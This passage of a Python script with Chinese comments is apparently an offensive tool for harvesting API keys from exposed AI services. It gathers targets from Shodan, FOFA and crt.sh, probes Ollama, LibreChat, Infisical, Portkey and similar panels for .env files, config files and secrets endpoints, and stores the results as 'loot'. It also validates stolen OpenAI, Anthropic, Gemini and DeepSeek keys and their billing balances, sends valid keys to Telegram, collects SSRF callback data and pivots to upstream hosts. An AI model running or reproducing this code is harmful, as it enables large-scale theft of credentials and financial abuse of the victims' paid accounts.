            keys+=s._ex(r.text,f"ollama_tags@{ip}:{pt}",ip,pt)
            log.info(f"Ollama tags: {ip}:{pt}")
        # /api/ps — 运行中的模型
        r=s._try("GET",f"{base}/api/ps",se,px)
        if r and r.status_code==200:keys+=s._ex(r.text,f"ollama_ps@{ip}:{pt}",ip,pt)
        # /.env / config
        for ep in["/.env","/api/config","/config.json"]:
            r=s._try("GET",f"{base}{ep}",se,px)
            if r and r.status_code==200:keys+=s._ex(r.text,f"ollama_cfg@{ip}:{pt}",ip,pt)
        return keys

    # ═══════ LibreChat ═══════
    def _attack_librechat(s,base,ip,pt,se,px):
        keys=[]
        for ep in["/api/config","/api/keys","/.env","/api/user"]:
            r=s._try("GET",f"{base}{ep}",se,px)
            if r and r.status_code==200:keys+=s._ex(r.text,f"librechat@{ip}:{pt}",ip,pt)
        return keys

    # ═══════ Infisical（密钥管理） ═══════
    def _attack_infisical(s,base,ip,pt,se,px):
        keys=[]
        for ep in["/api/v1/secrets","/api/v2/secrets","/api/v1/secret","/api/secrets",
                  "/api/v1/workspace","/api/v1/config","/.env"]:
            r=s._try("GET",f"{base}{ep}",se,px)
            if r and r.status_code==200:
                ks=s._ex(r.text,f"infisical@{ip}:{pt}",ip,pt)
                if ks:keys+=ks;log.info(f"Infisical {ep}: {ip}:{pt} → {len(ks)} keys")
        return keys

    # ═══════ Portkey（AI Gateway） ═══════
    def _attack_portkey(s,base,ip,pt,se,px):
        keys=[]
        for ep in["/api/v1/config","/api/v1/keys","/api/config","/.env",
                  "/api/v1/providers","/api/v1/virtual-keys"]:
            r=s._try("GET",f"{base}{ep}",se,px)
            if r and r.status_code==200:keys+=s._ex(r.text,f"portkey@{ip}:{pt}",ip,pt)
        return keys

    # ═══════ 单目标流水线 ═══════
    def _attack(s,t):
        ip,pt=str(t["ip"]),int(t["pt"]);uid=f"{ip}:{pt}"
        if uid in s.scanned:return[]
        network_failure=False
        _THREAD_CTX.network_failure = False
        px=_bind_proxy()
        sch="https" if str(pt)in("443","8443","9443")else"http"
        base=f"{sch}://{ip}:{pt}"
        
        # 恢复 Python 原生 requests ，避免了 cffi 多线程底层 C 扩展内存崩溃
        se=requests.Session();se.trust_env=False;se.verify=False
        ua=random.choice(UA_LIST)
        se.headers.update({
            "User-Agent":ua,
            "Accept":"application/json, text/plain, */*",
            "Accept-Language":"zh-CN,zh;q=0.9,en;q=0.8,en-US;q=0.7",
            "Accept-Encoding":"gzip, deflate, br",
            "Connection":"keep-alive",
            "Content-Type":"application/json",
            "Origin":base,
            "Referer":base+"/",
        })
        all_keys=[]
        panel = "unknown"
        try:
            panel=s._detect(base,se,px)
            if panel in("PROXY_ERROR", "CONN_ERROR", "TIMEOUT"):
                network_failure = True
                log.warning(f"  ⚠ {ip}:{pt} Network skip ({panel})")
            elif panel!="dead":
                log.info(f"  P1→ {ip}:{pt} [{panel}]")
                ks2=s._phase2_scan(base,ip,pt,se,px,panel)
                if ks2:all_keys+=ks2
                if panel=="openwebui":all_keys+=s._attack_openwebui(base,ip,pt,se,px)
                elif panel in("one_api","new_api","one_hub","one_api_no_omit"):all_keys+=s._attack_api_panel(base,ip,pt,se,px,panel)
                elif panel=="gptload":all_keys+=s._attack_gptload(base,ip,pt,se,px)
                elif panel=="litellm":all_keys+=s._attack_litellm(base,ip,pt,se,px)
                elif panel=="ollama":all_keys+=s._attack_ollama(base,ip,pt,se,px)
                elif panel=="librechat":all_keys+=s._attack_librechat(base,ip,pt,se,px)
                elif panel=="infisical":all_keys+=s._attack_infisical(base,ip,pt,se,px)
                elif panel=="portkey":all_keys+=s._attack_portkey(base,ip,pt,se,px)
                else:all_keys+=s._attack_other(base,ip,pt,se,px,panel)
            else:
                # 面板检测失败，尝试通用工具爆破
                ks_tool=s._attack_tools(base,ip,pt,se,px)
                if ks_tool:all_keys+=ks_tool
        except Exception as e:
            log.error(f"  ✗ {uid} crash: {type(e).__name__}: {str(e)[:100]}")
            traceback.print_exc(file=sys.stderr)
            panel = "error"
        finally:se.close()
        
        # 核心优化：如果是网络或代理临时阻断，不要将其拉入已扫描黑名单！
        network_failure = network_failure or getattr(_THREAD_CTX, 'network_failure', False)
        if network_failure:
            return []
        
        # 将收割状态同步到数据库 (SQLite 黑名单)
        panel_stat = panel if 'panel' in locals() else "unknown"
        keys_count = len(all_keys)
        with _SCAN_LOCK:
            try:
                conn = sqlite3.connect(DB_FILE, timeout=10)
                c = conn.cursor()
                c.execute('''INSERT OR REPLACE INTO targets (ip, pt, panel, keys_found, last_scanned)
                             VALUES (?, ?, ?, ?, CURRENT_TIMESTAMP)''', (ip, pt, panel_stat, keys_count))
                if all_keys:
                    for k in all_keys:
                        c.execute('''INSERT OR IGNORE INTO loot (ip, pt, ty, ky) VALUES (?, ?, ?, ?)''',
                                  (ip, pt, k['ty'], k['ky']))
                conn.commit()
                conn.close()
                s.scanned.add(uid)
            except Exception as e:
                log.error(f"DB Write Error: {e}")
        
        return all_keys

    # ═══════ 目标加载（智能端口过滤） ═══════
    # 区间匹配：覆盖 API 面板常见端口范围，避免遗漏非标端口上的合法面板
    # 设 NO_PORT_FILTER=1 禁用过滤，全量扫描
    @staticmethod
    def _is_api_port(p):
        if os.environ.get("NO_PORT_FILTER","")=="1":return True
        # 区间覆盖：80-90 / 443-444 / 1080 / 3000-3010 / 4000-4010
        #           5000-5010 / 7000-7010 / 8000-8010 / 8080-8090 / 8181
        #           8443-8444 / 8880-8890 / 9000-9010 / 9090 / 9410 / 9443
        #           18000-18100
        if p in(1080,7100,8181,9090,9410,9443):return True
        if 80<=p<=90:return True
        if 443<=p<=444:return True
        if 3000<=p<=3010:return True
        if 4000<=p<=4010:return True
        if 5000<=p<=5010:return True
        if 7000<=p<=7010:return True
        if 8000<=p<=8010:return True
        if 8080<=p<=8090:return True
        if 8443<=p<=8444:return True
        if 8880<=p<=8890:return True
        if 9000<=p<=9010:return True
        if 18000<=p<=18100:return True
        return False

    def _load(s):
        ts=[]
        skipped=0
        s.known_targets=set()
        if os.path.exists(TARGETS):
            for ln in open(TARGETS):
                ln=ln.strip()
                if not ln or ln.startswith("#"):continue
                uid=ln.split(",")[0].strip()
                s.known_targets.add(uid)
                if uid in s.scanned:continue
                try:
                    ip,p=uid.split(":")[0],int(uid.split(":")[1])if":"in uid else 3000
                    ipaddress.ip_address(ip)
                    if not(1<=p<=65535):continue
                    if not s._is_api_port(p):
                        skipped+=1
                        continue
                    ts.append({"ip":ip,"pt":p})
                except:pass
        if skipped>0:log.info(f"port filter: {skipped} non-api ports skipped (set NO_PORT_FILTER=1 to disable)")
        log.info(f"targets: {len(ts)} new / {len(s.scanned)} done")
        return ts

    # ═══════ main ═══════
    def run(s):
        if not os.path.exists(TARGETS) or os.path.getsize(TARGETS) == 0:
            log.info("targets.txt is empty, querying external sources for real-time targets...")
            ips = set()
            
            # IP过滤函数：过滤内网IP和测试IP
            def _is_valid_ip(ip):
                # 过滤内网IP
                if ip.startswith(('10.', '172.16.', '172.17.', '172.18.', '172.19.', 
                                   '172.20.', '172.21.', '172.22.', '172.23.', '172.24.',
                                   '172.25.', '172.26.', '172.27.', '172.28.', '172.29.',
                                   '172.30.', '172.31.', '192.168.', '127.', '0.')):
                    return False
                # 过滤测试IP
                if ip.startswith(('198.51.100.', '203.0.113.', '1.3.', '16.33.', '34.34.',
                                   '35.18.', '36.35.', '32.59.', '66.39.', '44.194.',
                                   '1.2.', '2.3.', '27.27.', '31.49.', '49.35.', '23.23.',
                                   '43.11.', '2.42.', '2.88.', '20.185.', '68.107.',
                                   '45.35.', '18.43.', '56.58.', '15.13.', '13.35.',
                                   '39.71.', '27.26.', '3.52.', '43.32.', '13.37.',
                                   '15.14.', '59.110.', '115.215.', '106.6.', '91.200.',
                                   '37.13.', '175.19.', '187.138.', '100.122.', '100.100.',
                                   '2.185.', '5.101.', '2.3.', '1.2.', '27.27.', '31.49.',
                                   '49.35.', '23.23.', '43.11.', '2.42.', '2.88.',
                                   '20.185.', '68.107.', '45.35.', '18.43.', '56.58.',
                                   '15.13.', '13.35.', '39.71.', '27.26.', '3.52.',
                                   '43.32.', '13.37.', '15.14.', '59.110.', '115.215.',
                                   '106.6.', '91.200.', '37.13.', '175.19.', '187.138.',
                                   '204.168.', '80.251.', '174.92.', '200.5.', '51.250.',
                                   '218.93.', '140.192.', '50.28.', '154.19.', '77.42.',
                                   '88.210.', '170.64.', '47.199.', '51.75.', '182.119.',
                                   '194.93.', '84.246.', '137.184.', '160.187.', '72.251.',
                                   '61.231.', '161.97.', '135.181.', '157.180.', '150.136.',
                                   '158.101.', '44.194.')):
                    return False
                return True
            
            # --- 1. Shodan ---
            if SHODAN_KEY:
                try:
                    log.info("Querying Shodan...")
                    api=__import__('shodan').Shodan(SHODAN_KEY)
                    for q in SHODAN_QUERIES:
                        for pg in range(1,3):
                            try:r=api.search(q,limit=100,page=pg)
                            except:break
                            for m in r.get("matches",[]):
                                ip_str = m['ip_str']
                                if _is_valid_ip(ip_str):
                                    ips.add(f"{ip_str}:{m['port']}")
                            time.sleep(0.3)
                except Exception as e:log.error(f"Shodan Error: {e}")
            
            # --- 2. FOFA ---
            if FOFA_EMAIL and FOFA_KEY:
                try:
                    log.info("Querying FOFA...")
                    fofa_api = __import__('fofa').Client(FOFA_EMAIL, FOFA_KEY)
                    for q in SHODAN_QUERIES: # Shodan 和 FOFA 的 query 多数可兼容(或需轻微调整)
                        try:
                            # 简化版 FOFA 语法转换
                            fq = q.replace('title:', 'title=').replace('port:', 'port=')
                            res = fofa_api.search(fq, size=100, fields="ip,port")
                            for m in res.get("results", []):
                                if len(m) == 2:
                                    ip_str = m[0]
                                    if _is_valid_ip(ip_str):
                                        ips.add(f"{ip_str}:{m[1]}")
                        except: pass
                except Exception as e:log.error(f"FOFA Error: {e}")

            # --- 3. crt.sh 无限白嫖 ---
            try:
                log.info("Querying crt.sh (Free)...")
                # 泛域名爆破：找一些常见的 API 面板子域名
                for sub in ["api.", "chat.", "ai.", "openai.", "llm."]:
                    r_crt = requests.get(f"https://crt.sh/?q={sub}%&output=json", timeout=10)
                    if r_crt.status_code == 200:
                        for entry in r_crt.json()[:100]:
                            domain = entry.get("name_value", "").strip()
                            if not domain or "*" in domain: continue
                            for p in [80, 443, 3000, 3001]:
                                ips.add(f"{domain}:{p}")
            except Exception as e:log.error(f"crt.sh Error: {e}")

            if not ips:
                log.error("No targets gathered from external sources. Exiting.")
                return

            existing = set()
            if os.path.exists(TARGETS):
                for ln in open(TARGETS): existing.add(ln.strip())
            ips |= existing
            with open(TARGETS,"w")as f:
                for ip in sorted(ips):f.write(ip+"\n")
            log.info(f"P0 External Sources → {len(ips)} targets gathered")
        ts=s._load()
        if not ts:log.info("No new targets.");return
        total=0
        with ThreadPoolExecutor(max_workers=MW)as p:
            for f in as_completed([p.submit(s._attack,t)for t in ts]):
                try:
                    ks=f.result()
                    if ks:
                        for k in ks:
                            # 二次验证密钥有效性
                            is_valid = s._verify_key(k)
                            k["valid"] = is_valid
                            s.keys.append(k)
                            # 全量明文显示（取消脱敏）
                            km=k['ky']
                            valid_mark = "✓" if is_valid else "?"
                            msg = f"  {valid_mark} {k['ip']}:{k['pt']} | {k['ty']} | {km}"
                            print(msg)
                            # 如果找到高价值情报（如 RCE 后门/无限余额的 Key），推送电报
                            if k['ty'] not in ("password", "db_url") and is_valid:
                                s._tg_notify(f"🎣 捕获大鱼!\n目标: {k['ip']}:{k['pt']}\n类型: {k['ty']}\n凭证: {km}\n来源: {k['src']}")
                        total+=len(ks)
                except Exception as e:
                    log.error(f"worker crash: {type(e).__name__}: {str(e)[:80]}")
        # SSRF 回调延迟收割（等待最后一批外带到达）
        with _STATE_LOCK:
            ssrf_hits=list(_ssrf_loot)
            _ssrf_loot.clear()
        if ssrf_hits:
            time.sleep(2)
            for hit in ssrf_hits:
                auth=hit["headers"].get("Authorization","")
                if auth:
                    for k in s._ex(auth,"ssrf_callback",":ssrf",0):s.keys.append(k)
                # 检查 body 中是否有 key 泄露
                body=hit.get("body","")
                if body and len(body)>10:
                    for k in s._ex(body,"ssrf_callback_body",":ssrf",0):s.keys.append(k)
        log.info(f"P5 Done: {total} keys this run | {len(s.keys)} total | proxy_fails={s.proxy_fails} | errors={dict(s.errors)} | pivot_candidates={len(s.pivot_targets)} | loot={LOOT}")
        # P5.5: 快速验证疑似上游 Key 和额度
        verify_eps={
            "openai":("GET","https://api.openai.com/v1/models","/dashboard/billing/subscription"),
            "claude":("GET","https://api.anthropic.com/v1/models",None),
            "gemini":("GET","https://generativelanguage.googleapis.com/v1beta/models?key={key}",None),
            "deepseek":("GET","https://api.deepseek.com/v1/models","/user/balance"),
            "groq":("GET","https://api.groq.com/openai/v1/models",None),
        }
        upstream=[k for k in s.keys if k['ty'] in verify_eps]
        if upstream:
            log.info(f"P5.5 Verifying {len(upstream)} upstream keys...")
            se_v=requests.Session();se_v.verify=False
            for k in upstream:
                try:
                    conf=verify_eps.get(k['ty'])
                    if not conf: continue
                    if len(conf) == 3: mtd, url_tpl, billing_ep = conf
                    else: mtd,url_tpl=conf; billing_ep=None
                    
                    url=url_tpl.replace("{key}",k['ky'])
                    r=se_v.request(mtd,url,headers={"Authorization":f"Bearer {k['ky']}"},timeout=8)
                    k["valid"]=(r.status_code==200)
                    
                    billing_info = ""
                    # 联动探测额度
                    if k["valid"] and billing_ep:
                        if k['ty'] == "openai":
                            rb = se_v.get(f"https://api.openai.com/v1{billing_ep}", headers={"Authorization":f"Bearer {k['ky']}"}, timeout=5)
                            if rb.status_code==200:
                                billing_info = f"[额度: {rb.json().get('hard_limit_usd', '未知')}]"
                        elif k['ty'] == "deepseek":
                            rb = se_v.get(f"https://api.deepseek.com{billing_ep}", headers={"Authorization":f"Bearer {k['ky']}"}, timeout=5)
                            if rb.status_code==200:
                                bal = rb.json().get('balance_infos', [{}])[0]
                                billing_info = f"[余额: {bal.get('total_balance', '未知')} {bal.get('currency', '')}]"

                    log_msg = f"{'✓' if k['valid'] else '✗'} {k['ty']}:{k['ky'][:12]}... {'valid' if k['valid'] else 'invalid'} {billing_info}"
                    log.info(f"  {log_msg}")
                    if k["valid"]: s._tg_notify(f"💎 有效上游 Key!\n{log_msg}\n完整: {k['ky']}")
                except:k["valid"]=False
        # 链式收割：SSRF 及内网上游提取 (最多5轮裂变，避免无限循环)
        chain_depth = 0
        max_chain_depth = 5
        while chain_depth < max_chain_depth:
            with _STATE_LOCK:
                ssrf_hits=list(_ssrf_loot)
                if ssrf_hits:
                    _ssrf_loot.clear()
                pivot_targets=list(s.pivot_targets)
                s.pivot_targets.clear()
            if ssrf_hits:
                time.sleep(1)
                for hit in ssrf_hits:
                    auth=hit["headers"].get("Authorization",""); body=hit.get("body","")
                    if auth: s._ex(auth,"ssrf_callback",":ssrf",0)
                    if body and len(body)>10: s._ex(body,"ssrf_callback",":ssrf",0)
            if not pivot_targets:
                break
            existing=set()
            if os.path.exists(TARGETS):
                for ln in open(TARGETS): existing.add(ln.strip())
            new_ones=[hp for hp in pivot_targets if hp not in existing]
            
            if new_ones:
                with open(TARGETS,"a")as f:
                    for hp in sorted(new_ones):f.write(hp+"\n")
                log.info(f"P6 Chain [{chain_depth+1}/{max_chain_depth}]: +{len(new_ones)} upstream targets → re-scan")
                ts2=s._load()
                if ts2:
                    total2=0
                    with ThreadPoolExecutor(max_workers=MW)as p2:
                        for f in as_completed([p2.submit(s._attack,t)for t in ts2]):
                            try:
                                ks=f.result()
                                if ks:
                                    for k in ks:s.keys.append(k)
                                    total2+=len(ks)
                            except Exception as e:
                                log.debug(f"chain attack error: {type(e).__name__}")
                    log.info(f"P6 Done [{chain_depth+1}/{max_chain_depth}]: +{total2} keys from upstream targets")
            chain_depth += 1
        with open(LOOT,"w")as f:json.dump(s.keys,f,indent=2,ensure_ascii=False)
        with open(KEYS_F,"w")as f:
            for k in s.keys:f.write(f"[{k['ty']}] {k['ky']}\n")
        # 生成报告
        s._generate_report()

if __name__=="__main__":
    KH().run()
